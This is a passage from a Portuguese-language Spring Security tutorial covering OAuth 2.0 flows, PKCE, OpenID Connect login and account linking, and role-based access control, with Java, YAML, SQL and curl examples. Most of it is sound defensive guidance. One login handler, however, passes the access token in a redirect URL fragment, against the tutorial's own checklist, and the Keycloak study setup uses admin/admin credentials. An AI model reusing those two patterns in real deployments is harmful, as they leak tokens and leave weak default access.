Com `issuer-uri`, o Spring baixa as chaves e valida assinatura, `iss` e `exp` sem você escrever um decoder. Os **scopes** do token viram authorities `SCOPE_*`.

### Spring: sua aplicação como *Client* (login social)

```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          github:
            client-id: ${GITHUB_CLIENT_ID}
            client-secret: ${GITHUB_CLIENT_SECRET}
            scope: read:user, user:email
```

```java
http.authorizeHttpRequests(a -> a.anyRequest().authenticated())
    .oauth2Login(Customizer.withDefaults());
```

O Spring gera sozinho `/oauth2/authorization/github`, trata o *callback*, troca o `code` e cria a sessão. Para chamar **outra API** em nome do usuário, use `OAuth2AuthorizedClientManager` / o `RestClient` com interceptor OAuth2.

### Emitindo tokens você mesmo?

Você pode **ser** o servidor de autorização. O **Spring Authorization Server** (incorporado ao Spring Security 7; confira) implementa OAuth 2.1/OIDC. Mas **operar um servidor de autorização é difícil**; muitas equipes usam **Keycloak**, Auth0, Okta, Cognito ou Entra ID e deixam a API como *Resource Server*. Regra prática: **não reinvente identidade** se um produto maduro resolve.

### Boas práticas

- Use **Authorization Code + PKCE** (descarte *Implicit* e *Password*).
- **Redirect URI exata**, sem curingas.
- **Scopes mínimos** (princípio do menor privilégio).
- Valide **`iss`**, **`aud`**, `exp` e o **scope** na API.
- Guarde **client secrets** em cofre, nunca no front-end.
- Tokens de acesso curtos; refresh com rotação.

### Mais exemplos na prática

#### Keycloak local para estudar

```yaml
services:
  keycloak:
    image: quay.io/keycloak/keycloak:latest
    command: ["start-dev", "--http-port=8081"]
    environment:
      KC_BOOTSTRAP_ADMIN_USERNAME: admin
      KC_BOOTSTRAP_ADMIN_PASSWORD: admin
    ports: ["8081:8081"]
```

```bash
# 1) criar realm "loja", 2) criar client "loja-api" (bearer-only) e "loja-web" (public, PKCE)
# 3) criar usuário e senha, 4) conferir os endpoints:
curl -s http://localhost:8081/realms/loja/.well-known/openid-configuration | jq '.authorization_endpoint, .token_endpoint, .jwks_uri'
```

#### Client credentials, ponta a ponta

```bash
curl -s -X POST http://localhost:8081/realms/loja/protocol/openid-connect/token \
  -d grant_type=client_credentials \
  -d client_id=servico-relatorios \
  -d client_secret=$SEGREDO | jq -r .access_token
```

```java
// no Spring, o lado cliente faz isso sozinho
@Bean
OAuth2AuthorizedClientManager clientManager(ClientRegistrationRepository registros,
                                            OAuth2AuthorizedClientService servico) {
    var provider = OAuth2AuthorizedClientProviderBuilder.builder()
        .clientCredentials()
        .refreshToken()
        .build();
    var manager = new AuthorizedClientServiceOAuth2AuthorizedClientManager(registros, servico);
    manager.setAuthorizedClientProvider(provider);
    return manager;
}
```

```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          relatorios:
            client-id: servico-relatorios
            client-secret: ${RELATORIOS_SECRET}
            authorization-grant-type: client_credentials
            scope: relatorios:ler
        provider:
          relatorios:
            token-uri: http://localhost:8081/realms/loja/protocol/openid-connect/token
```

```java
@Bean
RestClient relatoriosClient(RestClient.Builder builder, OAuth2AuthorizedClientManager manager) {
    var interceptor = new OAuth2ClientHttpRequestInterceptor(manager);   // nome varia por versão
    return builder.baseUrl("https://relatorios.interno").requestInterceptor(interceptor).build();
}
```

#### PKCE na mão (para entender o que a biblioteca faz)

```java
// 1) no início do fluxo, o cliente gera:
byte[] bytes = new byte[32];
new SecureRandom().nextBytes(bytes);
String codeVerifier = Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);

String codeChallenge = Base64.getUrlEncoder().withoutPadding().encodeToString(
    MessageDigest.getInstance("SHA-256").digest(codeVerifier.getBytes(StandardCharsets.US_ASCII)));
```

```text
# 2) redirecionamento ao servidor de autorização
GET /authorize
  ?response_type=code
  &client_id=loja-web
  &redirect_uri=https://app.loja.com/callback      ← cadastrada, exata, sem curinga
  &scope=openid%20profile%20email
  &state=aG9qZS1lLXVtLWRpYS1ib20                   ← aleatório, conferido na volta
  &code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM
  &code_challenge_method=S256
```

```bash
# 3) troca do código pelo token (o code_verifier prova que é o mesmo cliente)
curl -X POST https://auth.loja.com/token \
  -d grant_type=authorization_code \
  -d code=$CODE \
  -d redirect_uri=https://app.loja.com/callback \
  -d client_id=loja-web \
  -d code_verifier=$CODE_VERIFIER
```

#### Resource Server com scopes

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: http://localhost:8081/realms/loja
```

```java
http.authorizeHttpRequests(a -> a
    .requestMatchers(HttpMethod.GET,    "/api/pedidos/**").hasAuthority("SCOPE_pedidos:ler")
    .requestMatchers(HttpMethod.POST,   "/api/pedidos/**").hasAuthority("SCOPE_pedidos:escrever")
    .requestMatchers(HttpMethod.DELETE, "/api/pedidos/**").hasAuthority("SCOPE_pedidos:admin")
    .anyRequest().authenticated())
  .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()));
```

```java
// convertendo as roles do Keycloak (realm_access.roles) em authorities
@Bean
JwtAuthenticationConverter keycloakConverter() {
    var conversor = new JwtAuthenticationConverter();
    conversor.setJwtGrantedAuthoritiesConverter(jwt -> {
        var escopos = new JwtGrantedAuthoritiesConverter().convert(jwt);           // SCOPE_*
        Map<String, Object> realm = jwt.getClaim("realm_access");
        List<String> roles = realm == null ? List.of() : (List<String>) realm.getOrDefault("roles", List.of());
        var todas = new ArrayList<GrantedAuthority>(escopos);
        roles.forEach(r -> todas.add(new SimpleGrantedAuthority("ROLE_" + r.toUpperCase())));
        return todas;
    });
    return conversor;
}
```

#### Login social como *client*

```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          github:
            client-id: ${GITHUB_CLIENT_ID}
            client-secret: ${GITHUB_CLIENT_SECRET}
            scope: read:user, user:email
            redirect-uri: "{baseUrl}/login/oauth2/code/{registrationId}"
```

```java
@Bean
SecurityFilterChain web(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(a -> a.requestMatchers("/", "/erro").permitAll().anyRequest().authenticated())
        .oauth2Login(o -> o
            .loginPage("/login")
            .defaultSuccessUrl("/painel", true)
            .failureUrl("/login?erro"));
    return http.build();
}
```

```java
@GetMapping("/api/eu")
Map<String, Object> eu(@AuthenticationPrincipal OAuth2User user) {
    return Map.of("login", user.getAttribute("login"), "nome", user.getAttribute("name"));
}
```

#### Chamando outra API em nome do usuário

```java
@GetMapping("/api/meus-repos")
List<Map<String, Object>> repos(@RegisteredOAuth2AuthorizedClient("github") OAuth2AuthorizedClient cliente) {
    return RestClient.create()
        .get().uri("https://api.github.com/user/repos")
        .header(HttpHeaders.AUTHORIZATION, "Bearer " + cliente.getAccessToken().getTokenValue())
        .retrieve()
        .body(new ParameterizedTypeReference<>() {});
}
```

#### Checklist de revisão de um fluxo OAuth 2.0

```text
[ ] Fluxo é Authorization Code + PKCE (nunca Implicit nem Password)
[ ] redirect_uri cadastrada, exata, https, sem curinga
[ ] state gerado por requisição e conferido na volta
[ ] client_secret só em cliente confidencial (servidor), nunca em SPA/mobile
[ ] scopes mínimos e específicos por operação
[ ] a API valida iss, aud, exp e o scope exigido
[ ] access token curto; refresh com rotação
[ ] token nunca aparece em URL, log ou mensagem de erro
```

---

### Erros comuns

- Tratar OAuth 2.0 como mecanismo de **login** (use OIDC).
- Aceitar um token válido, mas emitido **para outra API** (`aud` não conferido).
- *Redirect URI* com curinga (permite roubo do `code`).
- Colocar `client_secret` em app mobile/SPA (público não guarda segredo).
- Ignorar `state` (abre brecha a CSRF de login).

### Exercícios

1. Desenhe de memória o fluxo Authorization Code + PKCE e explique para que serve cada parâmetro.
2. Suba um **Keycloak** com Docker, crie um *realm*, um cliente e um usuário e obtenha um token.
3. Configure sua API como *Resource Server* apontando para o Keycloak e exija um *scope*.
4. Implemente login com GitHub usando `oauth2Login` e imprima os dados do usuário em `/api/eu`.

```yaml
# docker-compose para estudo (Keycloak)
services:
  keycloak:
    image: quay.io/keycloak/keycloak:latest
    command: start-dev
    environment:
      KC_BOOTSTRAP_ADMIN_USERNAME: admin
      KC_BOOTSTRAP_ADMIN_PASSWORD: admin
    ports: ["8081:8080"]
```

---

## 6. OpenID Connect (OIDC)

**OpenID Connect** é uma **camada de identidade sobre o OAuth 2.0**. Se o OAuth responde "este app pode acessar X?", o OIDC acrescenta "**quem** é o usuário que acabou de entrar?".

### O que o OIDC adiciona

| Elemento | Descrição |
| --- | --- |
| **ID Token** | Um **JWT** que descreve a **autenticação** do usuário (`sub`, `name`, `email`, `iat`, `exp`, `nonce`…) |
| Scope `openid` | Obrigatório: é ele que "liga" o OIDC (`openid profile email`) |
| **UserInfo endpoint** | Devolve mais dados do usuário (nome, e-mail, foto) |
| **Discovery** | `/.well-known/openid-configuration` lista todos os endpoints e chaves |
| **JWKS** | Endpoint com as chaves públicas para validar assinaturas |

### ID token ≠ access token

| | ID Token | Access Token |
| --- | --- | --- |
| Para quem | O **client** (seu app) | A **API** (resource server) |
| Serve para | Saber **quem** logou | **Acessar** recursos |
| Enviar à API? | **Não** | **Sim** (`Authorization: Bearer`) |
| Formato | Sempre JWT | JWT ou opaco |

Erro clássico: mandar o ID token para a API como se fosse credencial de acesso.

### Claims padrão

```json
{
  "iss": "https://accounts.google.com",
  "sub": "110169484474386276334",
  "aud": "meu-client-id",
  "exp": 1797993600, "iat": 1797990000,
  "nonce": "n-0S6_WzA2Mj",
  "email": "ana@exemplo.com",
  "email_verified": true,
  "name": "Ana Souza",
  "picture": "https://…"
}
```

O **`sub`** é o identificador **estável** do usuário naquele provedor. **Não use o e-mail como chave de identidade** (pode mudar). Use o par (`iss`, `sub`).

### `nonce` e `state`

- `state`: liga a resposta ao pedido e previne CSRF no redirecionamento.
- `nonce`: vai dentro do ID token e **previne repetição** (*replay*) de um token interceptado.

O Spring gera e confere ambos para você.

### Login com OIDC no Spring

Com provedores conhecidos (Google, por exemplo), basta o *client id/secret*; o Spring descobre o resto:

```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          google:
            client-id: ${GOOGLE_CLIENT_ID}
            client-secret: ${GOOGLE_CLIENT_SECRET}
            scope: openid, profile, email
```

```java
@GetMapping("/api/eu")
Map<String, Object> eu(@AuthenticationPrincipal OidcUser user) {
    return Map.of(
        "sub", user.getSubject(),
        "email", user.getEmail(),
        "nome", user.getFullName(),
        "emailVerificado", user.getEmailVerified());
}
```

Para um provedor genérico (Keycloak), use `issuer-uri` e o Spring busca a configuração:

```yaml
spring.security.oauth2.client:
  registration:
    keycloak:
      client-id: meu-app
      client-secret: ${KC_SECRET}
      scope: openid, profile, email
      authorization-grant-type: authorization_code
  provider:
    keycloak:
      issuer-uri: https://auth.minhaempresa.com/realms/principal
```

### Vinculando o usuário externo ao seu banco

O login social prova quem é a pessoa, mas **seus dados e papéis** continuam no **seu** banco. Padrão comum:

```java
@Service
class UsuarioOidcService extends OidcUserService {

    private final UsuarioRepository repo;
    UsuarioOidcService(UsuarioRepository repo) { this.repo = repo; }

    @Override
    public OidcUser loadUser(OidcUserRequest req) {
        OidcUser oidc = super.loadUser(req);
        // encontra por (provedor, sub); cria no primeiro acesso com papel USER
        Usuario u = repo.findByProvedorAndSub(req.getClientRegistration().getRegistrationId(), oidc.getSubject())
            .orElseGet(() -> repo.save(Usuario.externo(oidc.getEmail(), oidc.getSubject())));
        // devolve authorities do SEU banco
        return new DefaultOidcUser(authoritiesDe(u), oidc.getIdToken(), oidc.getUserInfo());
    }
}
```

**Cuidado com a vinculação por e-mail:** só vincule contas por e-mail se `email_verified` for `true` e o provedor for confiável; caso contrário, um atacante cria uma conta no provedor com o seu e-mail e assume sua conta.

### Logout

OIDC define **logout iniciado pelo RP** (*RP-Initiated Logout*): além de encerrar a sessão local, redireciona ao provedor para encerrar a sessão de lá (`end_session_endpoint`).

```java
http.logout(l -> l.logoutSuccessHandler(oidcLogoutHandler(clientRegistrationRepository)));
```

### SSO

O **Single Sign-On** é a consequência natural: o usuário autentica **uma vez** no provedor de identidade e acessa várias aplicações sem novo login. Por isso Keycloak, Entra ID, Okta e similares existem.

### Quando usar cada coisa

| Necessidade | Escolha |
| --- | --- |
| API própria, usuários próprios, um só sistema | Login local + JWT próprio (tópicos 2 a 4) |
| "Entrar com Google/GitHub" | OIDC (OAuth2 Client) |
| Várias aplicações compartilhando login | OIDC com provedor central (Keycloak, Entra, Okta) |
| Serviço chamando serviço | OAuth2 *Client Credentials* |
| API recebendo tokens de um provedor | *Resource Server* (JWT/JWKS) |

### Mais exemplos na prática

#### Lendo a configuração de descoberta

```bash
curl -s https://accounts.google.com/.well-known/openid-configuration | jq '{
  issuer, authorization_endpoint, token_endpoint, userinfo_endpoint, jwks_uri,
  scopes_supported, id_token_signing_alg_values_supported }'
```

```json
{
  "issuer": "https://accounts.google.com",
  "authorization_endpoint": "https://accounts.google.com/o/oauth2/v2/auth",
  "token_endpoint": "https://oauth2.googleapis.com/token",
  "userinfo_endpoint": "https://openidconnect.googleapis.com/v1/userinfo",
  "jwks_uri": "https://www.googleapis.com/oauth2/v3/certs",
  "scopes_supported": ["openid", "email", "profile"]
}
```

É esse documento que permite ao Spring configurar tudo a partir de uma única propriedade `issuer-uri`.

#### Vários provedores ao mesmo tempo

```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          google:
            client-id: ${GOOGLE_CLIENT_ID}
            client-secret: ${GOOGLE_CLIENT_SECRET}
            scope: openid, profile, email
          github:
            client-id: ${GITHUB_CLIENT_ID}
            client-secret: ${GITHUB_CLIENT_SECRET}
            scope: read:user, user:email
          keycloak:
            client-id: loja-web
            client-secret: ${KC_SECRET}
            scope: openid, profile, email
            authorization-grant-type: authorization_code
        provider:
          keycloak:
            issuer-uri: http://localhost:8081/realms/loja
```

```html
<!-- links gerados pelo Spring -->
<a href="/oauth2/authorization/google">Entrar com Google</a>
<a href="/oauth2/authorization/github">Entrar com GitHub</a>
<a href="/oauth2/authorization/keycloak">Entrar com a conta corporativa</a>
```

#### Vinculando a conta externa ao usuário local

```java
@Entity
@Table(name = "identidade_externa",
       uniqueConstraints = @UniqueConstraint(columnNames = {"provedor", "sub"}))
class IdentidadeExterna {
    @Id @GeneratedValue Long id;
    @ManyToOne(fetch = FetchType.LAZY) Usuario usuario;
    String provedor;          // "google", "github", "keycloak"
    String sub;               // identificador estável NAQUELE provedor
    Instant vinculadoEm;
}
```

```java
@Service
class OidcVinculoService extends OidcUserService {

    private final UsuarioRepository usuarios;
    private final IdentidadeExternaRepository identidades;

    @Override
    @Transactional
    public OidcUser loadUser(OidcUserRequest req) {
        OidcUser oidc = super.loadUser(req);
        String provedor = req.getClientRegistration().getRegistrationId();
        String sub = oidc.getSubject();

        Usuario usuario = identidades.findByProvedorAndSub(provedor, sub)
            .map(IdentidadeExterna::getUsuario)
            .orElseGet(() -> vincularOuCriar(provedor, sub, oidc));

        if (!usuario.isAtivo()) throw new DisabledException("conta desativada");

        return new DefaultOidcUser(authoritiesDe(usuario), oidc.getIdToken(), oidc.getUserInfo(), "sub");
    }

    private Usuario vincularOuCriar(String provedor, String sub, OidcUser oidc) {
        String email = oidc.getEmail();
        boolean verificado = Boolean.TRUE.equals(oidc.getEmailVerified());

        Usuario usuario = (verificado ? usuarios.findByEmailIgnoreCase(email) : Optional.<Usuario>empty())
            .orElseGet(() -> usuarios.save(Usuario.externo(email, oidc.getFullName())));

        identidades.save(new IdentidadeExterna(usuario, provedor, sub));
        return usuario;
    }
}
```

> A linha `verificado ? … : Optional.empty()` é o ponto de segurança: **sem `email_verified`, nunca vincule a uma conta existente**. Caso contrário, qualquer pessoa cria uma conta no provedor com o e-mail da vítima e assume a conta local.

#### Trocando o login social por um JWT próprio

Padrão comum em SPA: o usuário entra pelo Google, e a sua API devolve **o seu** token.

```java
@Component
class SucessoOidcHandler implements AuthenticationSuccessHandler {

    private final TokenService tokens;

    @Override
    public void onAuthenticationSuccess(HttpServletRequest req, HttpServletResponse res,
                                        Authentication auth) throws IOException {
        var usuario = carregarLocal(auth);
        var par = tokens.emitirPar(usuario, null);

        ResponseCookie refresh = ResponseCookie.from("refresh", par.refreshToken())
            .httpOnly(true).secure(true).sameSite("Strict").path("/api/auth/refresh").build();
        res.addHeader(HttpHeaders.SET_COOKIE, refresh.toString());

        res.sendRedirect("https://app.loja.com/login/ok#access=" + par.accessToken());
    }
}
```

```java
http.oauth2Login(o -> o.successHandler(sucessoOidcHandler));
```

#### Logout que também encerra a sessão no provedor

```java
@Bean
LogoutSuccessHandler oidcLogout(ClientRegistrationRepository registros) {
    var handler = new OidcClientInitiatedLogoutSuccessHandler(registros);
    handler.setPostLogoutRedirectUri("{baseUrl}/");
    return handler;
}

@Bean
SecurityFilterChain web(HttpSecurity http, LogoutSuccessHandler oidcLogout) throws Exception {
    http.logout(l -> l.logoutSuccessHandler(oidcLogout));
    return http.build();
}
```

#### Lendo e validando um ID token manualmente

```java
@Service
class IdTokenService {

    Jwt validar(String idToken, String issuer, String clientId, String nonceEsperado) {
        JwtDecoder decoder = JwtDecoders.fromIssuerLocation(issuer);     // busca o JWKS
        Jwt jwt = decoder.decode(idToken);

        if (!jwt.getAudience().contains(clientId)) throw new BadCredentialsException("aud inválido");
        if (!issuer.equals(jwt.getIssuer().toString())) throw new BadCredentialsException("iss inválido");
        if (!Objects.equals(nonceEsperado, jwt.getClaimAsString("nonce")))
            throw new BadCredentialsException("nonce inválido (possível replay)");
        return jwt;
    }
}
```

#### Mapa de decisão

```text
Tenho usuários próprios, um sistema só
   → login local + JWT próprio (tópicos 2 a 4)

Quero "Entrar com Google/GitHub"
   → OIDC como OAuth2 Client (este tópico)

Tenho 5 aplicações internas e quero um login só
   → provedor central (Keycloak/Entra/Okta) + cada app como Client ou Resource Server

Serviço A chama o serviço B, sem usuário
   → OAuth2 Client Credentials (tópico 5)

Minha API recebe tokens de um provedor
   → Resource Server com issuer-uri (JWKS)
```

---

### Erros comuns

- Usar o ID token para chamar APIs.
- Identificar o usuário pelo e-mail em vez de (`iss`, `sub`).
- Vincular contas por e-mail **não verificado**.
- Não validar `iss`/`aud`/`nonce` (o Spring valida, mas implementações manuais esquecem).
- Reinventar login social sem biblioteca madura.

### Exercícios

1. Abra `/.well-known/openid-configuration` do Google (ou do seu Keycloak) e identifique `authorization_endpoint`, `token_endpoint` e `jwks_uri`.
2. Configure login com Google ou GitHub e imprima o `OidcUser` em um endpoint.
3. Persista o usuário no primeiro login pela chave (`provedor`, `sub`), com papel `USER`.
4. Explique, com suas palavras, por que o ID token não deve ir no cabeçalho `Authorization` da sua API.

---

## 7. RBAC: controle de acesso por papéis

**RBAC** (*Role-Based Access Control*) organiza permissões em **papéis**: em vez de dar permissões usuário por usuário, você atribui **papéis** e cada papel carrega suas permissões.

### Conceitos

```text
Usuário ──(tem)──► Papel ──(concede)──► Permissão
  Ana             GERENTE               pedido:ler, pedido:cancelar, relatorio:ver
  Bruno           ATENDENTE             pedido:ler, pedido:criar
```

| Termo | Exemplo |
| --- | --- |
| **Papel** (*role*) | `ADMIN`, `GERENTE`, `USER` |
| **Permissão** (*authority*/*privilege*) | `pedido:cancelar`, `usuario:excluir` |
| **Atribuição** | Quais papéis o usuário tem |

Benefícios: administração simples (muda o papel, muda para todos), auditoria clara e o **princípio do menor privilégio**.

### `ROLE_` vs authority: a pegadinha

No Spring, **papéis são authorities com o prefixo `ROLE_`**:

| Você escreve | O Spring procura a authority |
| --- | --- |
| `hasRole("ADMIN")` | `ROLE_ADMIN` |
| `hasAuthority("ROLE_ADMIN")` | `ROLE_ADMIN` |
| `hasAuthority("pedido:cancelar")` | `pedido:cancelar` |
| `hasAnyRole("ADMIN","GERENTE")` | `ROLE_ADMIN` **ou** `ROLE_GERENTE` |

Convenção prática: **papéis** (`ROLE_*`) para perfis grosseiros e **authorities finas** (`recurso:ação`) para permissões específicas.

### Modelagem no banco

```sql
create table papel (
  id bigint generated always as identity primary key,
  nome varchar(40) not null unique            -- 'ADMIN', 'USER'
);

create table permissao (
  id bigint generated always as identity primary key,
  nome varchar(60) not null unique            -- 'pedido:cancelar'
);

create table papel_permissao (
  papel_id bigint not null references papel(id),
  permissao_id bigint not null references permissao(id),
  primary key (papel_id, permissao_id)
);

create table usuario_papel (
  usuario_id bigint not null references usuario(id),
  papel_id bigint not null references papel(id),
  primary key (usuario_id, papel_id)
);
```

Carregando papéis **e** permissões como authorities:

```java
List<GrantedAuthority> authoritiesDe(Usuario u) {
    var lista = new ArrayList<GrantedAuthority>();
    for (Papel p : u.getPapeis()) {
        lista.add(new SimpleGrantedAuthority("ROLE_" + p.getNome()));
        for (Permissao perm : p.getPermissoes()) {
            lista.add(new SimpleGrantedAuthority(perm.getNome()));
        }
    }
    return lista;
}
```

### Hierarquia de papéis

Se `ADMIN` deve poder tudo que `GERENTE` pode, que por sua vez pode tudo que `USER` pode:

```java
@Bean
RoleHierarchy roleHierarchy() {
    return RoleHierarchyImpl.fromHierarchy("""
        ROLE_ADMIN > ROLE_GERENTE
        ROLE_GERENTE > ROLE_USER
        """);
}
```

Para valer na segurança de métodos, exponha também um `MethodSecurityExpressionHandler` que use essa hierarquia (confira a documentação da sua versão: o suporte a `RoleHierarchy` em `authorizeHttpRequests` e em métodos tem detalhes de configuração).

### Regras por rota e método HTTP

```java
http.authorizeHttpRequests(a -> a
    .requestMatchers("/api/auth/**").permitAll()
    .requestMatchers(HttpMethod.GET,    "/api/produtos/**").hasAnyRole("USER", "ADMIN")
    .requestMatchers(HttpMethod.POST,   "/api/produtos/**").hasRole("ADMIN")
    .requestMatchers(HttpMethod.DELETE, "/api/produtos/**").hasRole("ADMIN")
    .requestMatchers("/api/admin/**").hasRole("ADMIN")
    .anyRequest().denyAll());                 // o que não foi previsto é negado
```

### Limites do RBAC

RBAC responde "**que tipo** de usuário pode **que tipo** de operação". Ele **não** responde:

- "Esta pessoa pode ver **este** pedido?" (propriedade do dado).
- "Só em **horário comercial**" ou "só de dentro da rede da empresa" (contexto).

Para isso existem o **controle por posse** e o **ABAC** (*Attribute-Based Access Control*), no próximo tópico.

### Mais exemplos na prática

#### Migration do modelo de papéis e permissões

```sql
-- V20__rbac.sql
create table papel (
  id   bigint generated always as identity primary key,
  nome varchar(40) not null,
  descricao varchar(160),
  constraint uk_papel_nome unique (nome)
);

create table permissao (
  id   bigint generated always as identity primary key,
  nome varchar(60) not null,                       -- recurso:acao
  constraint uk_permissao_nome unique (nome)
);

create table papel_permissao (
  papel_id     bigint not null references papel(id) on delete cascade,
  permissao_id bigint not null references permissao(id) on delete cascade,
  primary key (papel_id, permissao_id)
);

create table usuario_papel (
  usuario_id bigint not null references usuario(id) on delete cascade,
  papel_id   bigint not null references papel(id),
  primary key (usuario_id, papel_id)
);

insert into papel (nome, descricao) values
  ('ADMIN','Acesso total'), ('GERENTE','Gestão de pedidos'), ('USER','Cliente');

insert into permissao (nome) values
  ('pedido:ler'), ('pedido:criar'), ('pedido:cancelar'),
  ('produto:ler'), ('produto:escrever'),
  ('usuario:ler'), ('usuario:escrever'), ('relatorio:ver');

insert into papel_permissao (papel_id, permissao_id)
select p.id, pe.id from papel p, permissao pe where p.nome = 'ADMIN';

insert into papel_permissao (papel_id, permissao_id)
select p.id, pe.id from papel p join permissao pe on pe.nome in
  ('pedido:ler','pedido:criar','pedido:cancelar','produto:ler','relatorio:ver')
where p.nome = 'GERENTE';

insert into papel_permissao (papel_id, permissao_id)
select p.id, pe.id from papel p join permissao pe on pe.nome in ('pedido:ler','pedido:criar','produto:ler')
where p.nome = 'USER';
```

#### Matriz de permissões (documente a sua)

| Operação | USER | GERENTE | ADMIN |
| --- | --- | --- | --- |
| Ver o próprio pedido | ✓ | ✓ | ✓ |
| Ver pedido de qualquer um | ✗ | ✓ | ✓ |
| Criar pedido | ✓ | ✓ | ✓ |
| Cancelar pedido | Só o próprio, em 24 h | ✓ | ✓ |
| Cadastrar produto | ✗ | ✗ | ✓ |
| Ver relatórios | ✗ | ✓ | ✓ |
| Gerenciar usuários | ✗ | ✗ | ✓ |

Essa tabela é o que você traduz em código — e o que o revisor confere.

#### Papéis no token e no `authorizeHttpRequests`

```java
@Bean
JwtAuthenticationConverter conversor() {
    var authorities = new JwtGrantedAuthoritiesConverter();
    authorities.setAuthoritiesClaimName("roles");
    authorities.setAuthorityPrefix("ROLE_");

    var conversor = new JwtAuthenticationConverter();
    conversor.setJwtGrantedAuthoritiesConverter(jwt -> {
        var lista = new ArrayList<GrantedAuthority>(authorities.convert(jwt));
        List<String> perms = jwt.getClaimAsStringList("perms");
        if (perms != null) perms.forEach(p -> lista.add(new SimpleGrantedAuthority(p)));
        return lista;                                   // ROLE_* e permissões finas juntas
    });
    return conversor;
}
```

```java
http.authorizeHttpRequests(a -> a
    .requestMatchers("/api/auth/**").permitAll()
    .requestMatchers(HttpMethod.GET,    "/api/produtos/**").hasAuthority("produto:ler")
    .requestMatchers(HttpMethod.POST,   "/api/produtos/**").hasAuthority("produto:escrever")
    .requestMatchers(HttpMethod.PUT,    "/api/produtos/**").hasAuthority("produto:escrever")
    .requestMatchers(HttpMethod.DELETE, "/api/produtos/**").hasRole("ADMIN")
    .requestMatchers("/api/relatorios/**").hasAnyRole("GERENTE", "ADMIN")
    .requestMatchers("/api/admin/**").hasRole("ADMIN")
    .anyRequest().authenticated());
```

> O token tem tamanho: colocar **200 permissões** em cada requisição é caro. Um meio-termo comum é levar só os papéis no token e resolver as permissões no servidor, com cache (Fase 5, tópico 15).

#### Hierarquia de papéis

```java
@Bean
static RoleHierarchy roleHierarchy() {
    return RoleHierarchyImpl.fromHierarchy("""
        ROLE_ADMIN > ROLE_GERENTE
        ROLE_GERENTE > ROLE_USER
        """);
}

@Bean
static MethodSecurityExpressionHandler methodSecurityExpressionHandler(RoleHierarchy hierarquia) {
    var handler = new DefaultMethodSecurityExpressionHandler();
    handler.setRoleHierarchy(hierarquia);              // faz @PreAuthorize respeitar a hierarquia
    return handler;
}
```

```java
@Test void adminHerdaPermissoesDeUser() throws Exception {
    mvc.perform(get("/api/pedidos").with(jwt().authorities(new SimpleGrantedAuthority("ROLE_ADMIN"))))
       .andExpect(status().isOk());      // mesmo que a rota exija ROLE_USER
}
```

#### Administração de papéis (só para admin, e auditada)

```java
@RestController
@RequestMapping("/api/admin/usuarios")
@PreAuthorize("hasRole('ADMIN')")                      // vale para todos os métodos da classe
class AdminUsuarioController {

    @GetMapping
    Page<UsuarioResumo> listar(@PageableDefault Pageable p) { return service.listar(p); }

    @PatchMapping("/{id}/papeis")
    UsuarioResumo definirPapeis(@PathVariable Long id, @Valid @RequestBody PapeisRequest req,
                                @AuthenticationPrincipal UsuarioAutenticado quemFez) {
        return service.definirPapeis(id, req.papeis(), quemFez.getId());
    }

    @PatchMapping("/{id}/ativo")
    UsuarioResumo ativar(@PathVariable Long id, @RequestBody AtivoRequest req) {
        return service.definirAtivo(id, req.ativo());
    }
}
```

```java
@Transactional
public UsuarioResumo definirPapeis(Long alvoId, Set<String> nomes, Long autorId) {
    if (alvoId.equals(autorId) && !nomes.contains("ADMIN")) {
        throw new RegraDeNegocio("Você não pode remover o próprio papel de administrador");
    }
    Usuario alvo = repo.findById(alvoId).orElseThrow();
    Set<Papel> novos = papeis.findByNomeIn(nomes);
    if (novos.size() != nomes.size()) throw new RegraDeNegocio("Papel inexistente");

    auditoria.registrar("PAPEIS_ALTERADOS", autorId,
        Map.of("alvo", alvoId, "de", alvo.nomesDosPapeis(), "para", nomes));

    alvo.definirPapeis(novos);
    alvo.incrementarTokenVersion();          // o token antigo ainda carrega os papéis antigos!
    return UsuarioResumo.de(alvo);
}
```

#### RBAC × ABAC

```java
// RBAC: depende do papel
@PreAuthorize("hasRole('GERENTE')")
void aprovar(Long pedidoId) { }

// ABAC: depende de atributos (valor, horário, departamento, dono)
@PreAuthorize("""
    hasRole('GERENTE')
    and #valor <= @limites.deAprovacaoPara(authentication.name)
    and @calendario.emHorarioComercial()
    """)
void aprovarComLimite(Long pedidoId, BigDecimal valor) { }
```

```java
@Component("limites")
class LimitesDeAprovacao {
    BigDecimal deAprovacaoPara(String login) { /* consulta cacheada */ return new BigDecimal("10000"); }
}
```

---

### Erros comuns

- `hasRole("ROLE_ADMIN")`: o Spring já acrescenta o prefixo; o resultado procura `ROLE_ROLE_ADMIN`.
- Papéis demais ou "super papel" distribuído a todos.
- Esquecer `anyRequest().denyAll()`/`authenticated()` ao final.
- Guardar o papel apenas no front-end.
- Alterar papéis do usuário e **não** invalidar o token antigo (que ainda carrega o papel antigo).

### Exercícios

1. Modele `usuario`, `papel`, `permissao` e as tabelas de junção com migrations Flyway (Fase 5).
2. Crie os papéis `ADMIN` e `USER` e faça `/api/admin/**` aceitar só `ADMIN`.
3. Defina authorities finas (`pedido:ler`, `pedido:cancelar`) e proteja uma rota com `hasAuthority`.
4. Implemente a hierarquia `ADMIN > USER` e teste.

---
## 8. Controle de permissões: métodos, dados e posse

A regra por rota diz "quem entra". Mas a falha mais comum em APIs reais é outra: **o usuário certo acessando o dado errado**. Este tópico trata da segurança **no método** e **por dono do recurso**.

### Segurança de métodos

Habilite uma vez:

```java
@Configuration
@EnableMethodSecurity            // ativa @PreAuthorize, @PostAuthorize, @PreFilter, @PostFilter
class MethodSecurityConfig {}
```

Por baixo, é **AOP** (Fase 4): o Spring cria um **proxy** que avalia a regra **antes** (ou depois) do método. Portanto valem as mesmas armadilhas de proxy: a **auto-invocação** (`this.metodo()`) **ignora** a regra.

```java
@Service
class PedidoService {

    @PreAuthorize("hasRole('ADMIN')")
    void excluir(Long id) { ... }

    @PreAuthorize("hasAuthority('pedido:cancelar')")
    void cancelar(Long id) { ... }

    @PreAuthorize("hasAnyRole('ADMIN','GERENTE')")
    List<Pedido> listarTodos() { ... }
}
```

| Anotação | Quando avalia | Uso |
| --- | --- | --- |
